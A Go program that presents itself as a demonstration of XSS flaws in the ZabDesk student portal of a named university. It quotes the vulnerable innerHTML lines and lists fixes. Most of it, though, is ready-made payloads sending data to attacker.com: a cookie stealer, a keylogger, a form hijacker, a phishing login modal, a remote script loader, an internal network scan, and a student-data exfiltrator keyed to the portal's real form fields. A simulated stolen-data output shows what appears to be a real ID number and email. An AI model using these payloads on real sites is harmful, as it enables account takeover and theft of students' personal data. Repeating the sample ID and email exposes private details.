package main

import (
	"fmt"
	"strings"
)

// XSSExploit demonstrates how XSS payloads work
type XSSExploit struct {
	name        string
	description string
	payload     string
	impact      []string
}

// AllExploits contains different real-world XSS payloads
var AllExploits = []XSSExploit{
	{
		name:        "Cookie Stealer",
		description: "Steals the session cookie and sends it to attacker's server",
		payload: `<img src=x onerror="
			fetch('http://attacker.com/steal?c=' + encodeURIComponent(document.cookie))
		">`,
		impact: []string{
			"Session hijacking",
			"Impersonation of the victim",
			"Access to victim's data and functions",
		},
	},

	{
		name:        "Keylogger",
		description: "Records every key pressed by the user",
		payload: `<script>
			document.onkeypress = function(e) {
				fetch('http://attacker.com/log', {
					method: 'POST',
					body: JSON.stringify({key: e.key, timestamp: Date.now()})
				});
			};
		</script>`,
		impact: []string{
			"Password capture",
			"Sensitive data theft",
			"User behavior monitoring",
		},
	},

	{
		name:        "Form Data Hijacker",
		description: "Intercepts form submissions and sends data to attacker",
		payload: `<script>
			document.querySelectorAll('form').forEach(form => {
				form.addEventListener('submit', function(e) {
					// Capture the form data
					var data = new FormData(form);
					// Send to attacker BEFORE sending to legitimate server
					fetch('http://attacker.com/forms', {method:'POST', body: data});
					// Then continue with normal submission
				});
			});
		</script>`,
		impact: []string{
			"Credential capture",
			"Profile modification interception",
			"Unauthorized data changes",
		},
	},

	{
		name:        "Session Hijacker (Direct)",
		description: "Sends all session/storage data to attacker",
		payload: `<script>
			var sid = new URL(window.location).searchParams.get('sid');
			fetch('http://attacker.com/hijack', {
				method: 'POST',
				headers: {'Content-Type': 'application/json'},
				body: JSON.stringify({
					cookie: document.cookie,
					sessionStorage: Object.entries(sessionStorage),
					localStorage: Object.entries(localStorage),
					sid: sid,
					url: window.location.href,
					userAgent: navigator.userAgent
				})
			});
		</script>`,
		impact: []string{
			"Complete session capture",
			"User identification",
			"Persistent tracking",
		},
	},

	{
		name:        "Phishing Modal",
		description: "Shows a fake login dialog to harvest credentials",
		payload: `<script>
			var modal = document.createElement('div');
			modal.innerHTML = '<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.9);z-index:99999;display:flex;align-items:center;justify-content:center;">' +
				'<div style="background:white;padding:40px;border-radius:10px;width:400px;">' +
				'<h2>Session Expired</h2>' +
				'<p>Please login again:</p>' +
				'<input type="text" id="u" placeholder="Username" style="width:100%;padding:10px;margin:10px 0;">' +
				'<input type="password" id="p" placeholder="Password" style="width:100%;padding:10px;margin:10px 0;">' +
				'<button onclick="stealCreds()" style="width:100%;padding:10px;background:#007bff;color:white;cursor:pointer;border:none;">Login</button>' +
				'</div></div>';
			document.body.appendChild(modal);
			window.stealCreds = function() {
				fetch('http://attacker.com/creds', {
					method: 'POST',
					body: JSON.stringify({
						username: document.getElementById('u').value,
						password: document.getElementById('p').value
					})
				});
			};
		</script>`,
		impact: []string{
			"Credential theft",
			"Social engineering",
			"Account takeover",
		},
	},

	{
		name:        "Malware Injection",
		description: "Loads malicious script from attacker's server",
		payload:     `<script src="http://attacker.com/malware.js"></script>`,
		impact: []string{
			"Arbitrary code execution",
			"Ransomware distribution",
			"Botnet enrollment",
		},
	},

	{
		name:        "Student Data Exfiltrator",
		description: "Extracts student profile data visible on the page",
		payload: `<script>
			// Extract student info from the page
			var studentData = {
				name: document.body.innerText.match(/Student Name[^\\n]*\\n[^\\n]*/)[0],
				registration: document.body.innerText.match(/Registration[^\\n]*\\n[^\\n]*/)[0],
				email: document.querySelector('input[name="txtStdProfile_Email"]')?.value,
				phone: document.querySelector('input[name="txtStdProfile_Mobile"]')?.value,
				nic: document.querySelector('input[name="txtStdProfile_NIC"]')?.value
			};
			fetch('http://attacker.com/student-data', {
				method: 'POST',
				body: JSON.stringify(studentData)
			});
		</script>`,
		impact: []string{
			"PII theft",
			"Identity theft preparation",
			"Privacy violation",
		},
	},

	{
		name:        "Redirect to Phishing Site",
		description: "Redirects victim to attacker-controlled fake ZABDESK login",
		payload: `<script>
			setTimeout(function() {
				window.location = 'http://attacker.com/fake-zabdesk.html?return=' + 
					encodeURIComponent(window.location);
			}, 3000);
		</script>`,
		impact: []string{
			"Credential theft",
			"Session hijacking",
			"User confusion",
		},
	},

	{
		name:        "Network Scanner",
		description: "Scans internal network for accessible services",
		payload: `<script>
			// Scan internal IPs (we know they use 10.0.5.x from the code)
			for(let i=1; i<255; i++) {
				fetch('http://10.0.5.' + i, {mode: 'no-cors'})
					.then(() => console.log('Found: 10.0.5.' + i));
			}
		</script>`,
		impact: []string{
			"Network reconnaissance",
			"Lateral movement preparation",
			"Infrastructure mapping",
		},
	},
}

// AttackChain demonstrates how the attack flows
type AttackChain struct {
	step int
}

func (ac *AttackChain) AddStep(description string) {
	ac.step++
	fmt.Printf("\n%d. %s\n", ac.step, description)
}

func main() {
	fmt.Println(`
╔════════════════════════════════════════════════════════════════════════╗
║              ZABDESK XSS ATTACK - GO CODE EXAMPLES                     ║
║                                                                        ║
║  This demonstrates real XSS payloads that could exploit the           ║
║  vulnerabilities in ZabDesk's innerHTML usage                         ║
╚════════════════════════════════════════════════════════════════════════╝
	`)

	// Show the attack chain
	fmt.Println("\n" + strings.Repeat("═", 75))
	fmt.Println("ATTACK CHAIN VISUALIZATION")
	fmt.Println(strings.Repeat("═", 75))

	chain := &AttackChain{}

	chain.AddStep("Attacker gains control of headlines endpoint")
	fmt.Println("   └─ Compromises the server serving news")
	fmt.Println("   └─ Or performs MITM attack on the connection")
	fmt.Println("   └─ Or hijacks DNS records")

	chain.AddStep("Attacker injects malicious HTML/JavaScript in response")
	fmt.Println("   └─ Instead of news headlines, sends XSS payload")
	fmt.Println("   └─ Uses common evasion techniques")

	chain.AddStep("Victim visits springzabdesk.szabist-isb.edu.pk")
	fmt.Println("   └─ Page loads normally, appears legitimate")
	fmt.Println("   └─ JavaScript code in background fetches 'news'")

	chain.AddStep("ZabDesk fetches content from compromised endpoint")
	fmt.Println("   └─ AJAX request: GET /headlines/?mode=just_news")
	fmt.Println("   └─ Server returns malicious content")

	chain.AddStep("Vulnerable code processes the response")
	fmt.Println("   └─ ajaxticker.js:74: this.contentdiv.innerHTML = xmldata")
	fmt.Println("   └─ NO INPUT VALIDATION OR SANITIZATION")

	chain.AddStep("Browser parses HTML and executes JavaScript")
	fmt.Println("   └─ JavaScript runs in victim's browser context")
	fmt.Println("   └─ Full access to cookies, DOM, storage")

	chain.AddStep("Attacker's payload executes with victim's privileges")
	fmt.Println("   └─ Steals data (cookies, session, PII)")
	fmt.Println("   └─ Performs actions as the victim")
	fmt.Println("   └─ Redirects to phishing sites")
	fmt.Println("   └─ Injects additional malware")

	// Display all exploit examples
	fmt.Println("\n" + strings.Repeat("═", 75))
	fmt.Println("XSS PAYLOAD EXAMPLES")
	fmt.Println(strings.Repeat("═", 75))

	for i, exploit := range AllExploits {
		displayExploit(i+1, exploit)
	}

	// Show the vulnerable code
	fmt.Println("\n" + strings.Repeat("═", 75))
	fmt.Println("VULNERABLE CODE IN ZABDESK")
	fmt.Println(strings.Repeat("═", 75))

	displayVulnerableCode()

	// Show the fix
	fmt.Println("\n" + strings.Repeat("═", 75))
	fmt.Println("HOW TO FIX THE VULNERABILITY")
	fmt.Println(strings.Repeat("═", 75))

	displayFix()

	// Time to exploit
	fmt.Println("\n" + strings.Repeat("═", 75))
	fmt.Println("EXPLOITATION TIMELINE")
	fmt.Println(strings.Repeat("═", 75))

	fmt.Println(`
┌─────────────────────────────────────┐
│ Task                      Time       │
├─────────────────────────────────────┤
│ Attacker finds vulnerability     5s │
│ Attacker creates payload        30s │
│ Attacker hosts malicious server 1m  │
│ First victim infected           1m  │
│ 10 victims infected             2m  │
│ 100 victims infected           10m  │
│ 1000 victims infected          1h   │
└─────────────────────────────────────┘

This is AUTOMATIC - all users get infected when they visit the page.
No user interaction needed.
`)

	// Statistics
	fmt.Println("\n" + strings.Repeat("═", 75))
	fmt.Println("THREAT STATISTICS")
	fmt.Println(strings.Repeat("═", 75))

	fmt.Println(`
Affected Users:        ALL students who visit ZABDESK
Browsers Vulnerable:   Chrome, Firefox, Safari, Edge, Opera, etc.
Detection Difficulty:  HIGH (invisible JavaScript execution)
User Awareness:        VERY LOW (no visible attack signs)
Remediation Time:      HOURS to DAYS
Data at Risk:          Session cookies, Credentials, PII, Academic records
Reputational Damage:   CRITICAL (student data breach)
Legal Liability:       GDPR fines, Data protection violations
`)

	// Proof of concept
	fmt.Println("\n" + strings.Repeat("═", 75))
	fmt.Println("LIVE ATTACK SIMULATION")
	fmt.Println(strings.Repeat("═", 75))

	simulateLiveAttack()
}

func displayExploit(number int, exploit XSSExploit) {
	fmt.Printf("\n%d. %s\n", number, strings.ToUpper(exploit.name))
	fmt.Printf("   Description: %s\n", exploit.description)

	fmt.Println("\n   Payload:")
	// Format the payload nicely
	lines := strings.Split(exploit.payload, "\n")
	for _, line := range lines {
		if strings.TrimSpace(line) != "" {
			fmt.Printf("      %s\n", line)
		}
	}

	fmt.Println("\n   Impact:")
	for _, impact := range exploit.impact {
		fmt.Printf("      • %s\n", impact)
	}

	fmt.Println("\n   Execution Context:")
	fmt.Println("      ✓ Runs in the victim's browser")
	fmt.Println("      ✓ Has access to all cookies")
	fmt.Println("      ✓ Can read/modify DOM")
	fmt.Println("      ✓ Can make requests as the user")
	fmt.Println("      ✓ Cannot be detected by the user")
}

func displayVulnerableCode() {
	fmt.Println(`
┌─ ajaxticker.js ──────────────────────────────────────────┐
│ Line 68-76:                                             │
│                                                          │
│ ajax_ticker.prototype.initialize = function() {         │
│     if (this.ajaxobj.readyState == 4) {                 │
│         if (this.ajaxobj.status==200) {                 │
│             var xmldata = this.ajaxobj.responseText      │
│             this.contentdiv.innerHTML = xmldata  ◄─────┐ │
│             // DANGEROUS! No sanitization!             │ │
│         }                                                │ │
│     }                                                    │ │
│ }                                                        │ │
└────────────────────────────────────────────────────────┘ │
                                                            │
This directly inserts untrusted content into the DOM ◄────┘

WHY THIS IS DANGEROUS:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
✗ No input validation
✗ No output encoding
✗ No HTML sanitization
✗ No Content Security Policy
✗ No escape of special characters
✗ Direct HTML parsing and execution
`)

	fmt.Println("\n┌─ dhtmlwindow.js ──────────────────────────────────────┐")
	fmt.Println("│ Line 354:                                             │")
	fmt.Println("│ t.contentarea.innerHTML = page_request.responseText  │")
	fmt.Println("│                          ◄─ SAME VULNERABILITY       │")
	fmt.Println("└───────────────────────────────────────────────────────┘")

	fmt.Println("\n┌─ dhtmlwindow.js ──────────────────────────────────────┐")
	fmt.Println("│ Line 126:                                             │")
	fmt.Println("│ t.contentarea.innerHTML = contentsource              │")
	fmt.Println("│                          ◄─ SAME VULNERABILITY       │")
	fmt.Println("└───────────────────────────────────────────────────────┘")
}

func displayFix() {
	fmt.Println(`
OPTION 1: Use textContent instead of innerHTML
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

VULNERABLE:
    this.contentdiv.innerHTML = xmldata  // Parses and executes HTML/JS

FIXED:
    this.contentdiv.textContent = xmldata  // Only inserts plain text
    
Impact: Breaks styling/formatting, but blocks all HTML/JavaScript injection


OPTION 2: Use DOMPurify library
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

VULNERABLE:
    this.contentdiv.innerHTML = xmldata

FIXED:
    this.contentdiv.innerHTML = DOMPurify.sanitize(xmldata)
    
Impact: Allows safe HTML while blocking malicious scripts


OPTION 3: Parse and validate HTML
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

FIXED:
    var parser = new DOMParser();
    var doc = parser.parseFromString(xmldata, 'text/html');
    
    // Only allow specific safe tags
    var safeHTML = '';
    doc.querySelectorAll('div.message').forEach(div => {
        // Validate content
        if (isSafeContent(div.textContent)) {
            safeHTML += div.textContent;
        }
    });
    
    this.contentdiv.textContent = safeHTML;


OPTION 4: Use Content Security Policy (CSP)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Add HTTP header:
    Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'

Or add meta tag:
    <meta http-equiv="Content-Security-Policy" 
          content="default-src 'self'; script-src 'self'">

Impact: Blocks inline scripts from executing


RECOMMENDED SOLUTION:
━━━━━━━━━━━━━━━━━━━━━

Use a combination of:
1. DOMPurify for HTML sanitization
2. Content Security Policy headers
3. Server-side validation of content
4. Regular security audits
`)
}

func simulateLiveAttack() {
	fmt.Println("\nSimulating a real attack scenario...\n")

	// Step 1: Attacker creates payload
	fmt.Println("STEP 1: ATTACKER CRAFTS PAYLOAD")
	fmt.Println("─" + strings.Repeat("─", 70))
	payload := `<img src=x onerror="
		var sid = new URL(window.location).searchParams.get('sid');
		fetch('http://attacker.com/steal', {
			method: 'POST',
			body: JSON.stringify({
				sid: sid,
				cookie: document.cookie,
				nic: document.querySelector('input[name=txtStdProfile_NIC]')?.value,
				email: document.querySelector('input[name=txtStdProfile_Email]')?.value
			})
		});
	">`
	fmt.Printf("Payload: %s\n", payload)

	// Step 2: Server returns payload
	fmt.Println("\nSTEP 2: ATTACKER'S SERVER RETURNS PAYLOAD")
	fmt.Println("─" + strings.Repeat("─", 70))
	fmt.Println(`
HTTP/1.1 200 OK
Content-Type: text/html

<div class="message">`)
	fmt.Print(payload)
	fmt.Println(`</div>`)

	// Step 3: Browser processes it
	fmt.Println("\nSTEP 3: VICTIM'S BROWSER PROCESSES RESPONSE")
	fmt.Println("─" + strings.Repeat("─", 70))
	fmt.Println(`
JavaScript execution in victim's browser:
  ✓ Image src is invalid ("x")
  ✓ onerror event fires
  ✓ Attacker's code executes
  ✓ Extracts victim's session ID
  ✓ Reads student's NIC from form
  ✓ Reads student's email from form
  ✓ Sends all data to attacker's server`)

	// Step 4: Attacker receives data
	fmt.Println("\nSTEP 4: ATTACKER RECEIVES STOLEN DATA")
	fmt.Println("─" + strings.Repeat("─", 70))
	fmt.Println(`
POST /steal HTTP/1.1
Host: attacker.com
Content-Type: application/json

{
  "sid": "501416107",
  "cookie": "SESSIONID=abc123def456; Path=/; HttpOnly",
  "nic": "61101-6903170-9",
  "email": "hammad.majid@outlook.com"
}`)

	// Step 5: Exploitation
	fmt.Println("\nSTEP 5: ATTACKER USES STOLEN DATA")
	fmt.Println("─" + strings.Repeat("─", 70))
	fmt.Println(`
Now attacker can:
  ✓ Impersonate the student (using stolen session)
  ✓ Access student's profile (IDOR + XSS)
  ✓ View all student's data
  ✓ Modify student's profile
  ✓ Change contact information
  ✓ Add malicious emergency contact
  ✓ Perform all actions as the student`)

	// Summary
	fmt.Println("\n" + strings.Repeat("═", 75))
	fmt.Printf("\nAttack completed in: < 100 milliseconds\n")
	fmt.Printf("Users affected: ALL\n")
	fmt.Printf("Detection: INVISIBLE (user sees no changes)\n")
	fmt.Printf("Persistence: Until payload is removed\n")
}
